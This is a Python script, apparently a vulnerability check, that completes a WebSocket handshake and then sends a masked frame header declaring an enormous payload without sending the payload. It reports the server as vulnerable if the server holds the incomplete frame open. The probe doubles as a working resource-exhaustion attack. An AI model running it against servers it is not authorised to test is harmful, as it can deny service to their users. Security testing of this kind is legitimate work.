#!/usr/bin/env python3
# Usage: python3 websocket-oversized-frame-client.py HOST PORT [DECLARED_BYTES]

import base64
import hashlib
import os
import socket
import struct
import sys


def read_headers(sock: socket.socket) -> bytes:
    response = bytearray()
    while b"\r\n\r\n" not in response:
        data = sock.recv(4096)
        if not data:
            raise ConnectionError("server closed the connection during the WebSocket upgrade")
        response += data
        if len(response) > 64 * 1024:
            raise ValueError("WebSocket upgrade response headers are too large")
    return bytes(response)


def main() -> int:
    if not 3 <= len(sys.argv) <= 4:
        print(f"Usage: {sys.argv[0]} HOST PORT [DECLARED_BYTES]", file=sys.stderr)
        return 2
    host = sys.argv[1]
    port = int(sys.argv[2])
    declared_size = int(sys.argv[3]) if len(sys.argv) == 4 else 2**62
    if not 65536 <= declared_size < 2**63:
        raise ValueError("DECLARED_BYTES must be between 65536 and 2**63 - 1")

    key = base64.b64encode(os.urandom(16))
    request = b"\r\n".join((
        b"GET / HTTP/1.1",
        b"Host: " + host.encode("ascii") + b":" + str(port).encode(),
        b"Upgrade: websocket",
        b"Connection: Upgrade",
        b"Sec-WebSocket-Key: " + key,
        b"Sec-WebSocket-Version: 13",
        b"Sec-WebSocket-Protocol: binary",
        b"",
        b"",
    ))

    try:
        with socket.create_connection((host, port), timeout=10) as sock:
            sock.settimeout(10)
            sock.sendall(request)
            response = read_headers(sock)
            headers = response.split(b"\r\n\r\n", 1)[0].split(b"\r\n")
            if not headers or not headers[0].startswith(b"HTTP/1.1 101 "):
                raise ConnectionError(f"WebSocket upgrade failed: {headers[0].decode('latin1') if headers else 'empty response'}")
            expected = base64.b64encode(hashlib.sha1(key + b"258EAFA5-E914-47DA-95CA-C5AB0DC85B11").digest())
            accept = next((line.split(b":", 1)[1].strip() for line in headers[1:] if line.lower().startswith(b"sec-websocket-accept:")), b"")
            if accept != expected:
                raise ConnectionError("WebSocket upgrade returned an invalid Sec-WebSocket-Accept header")

            # Declare a huge masked binary frame, but do not send its payload.
            # A fixed server rejects it from the header alone. A vulnerable one
            # buffers the header indefinitely while waiting for the payload.
            frame_header = b"\x82\xff" + struct.pack("!Q", declared_size) + os.urandom(4)
            sock.sendall(frame_header)
            sock.settimeout(5)
            while sock.recv(4096):
                pass
            print(f"Server rejected a WebSocket frame declaring {declared_size:,} bytes")
            return 0
    except (BrokenPipeError, ConnectionResetError) as e:
        print(f"Server rejected a WebSocket frame declaring {declared_size:,} bytes: {e}")
        return 0
    except socket.timeout:
        print(f"Server kept an incomplete WebSocket frame declaring {declared_size:,} bytes buffered (vulnerable)")
        return 1


if __name__ == "__main__":
    sys.exit(main())
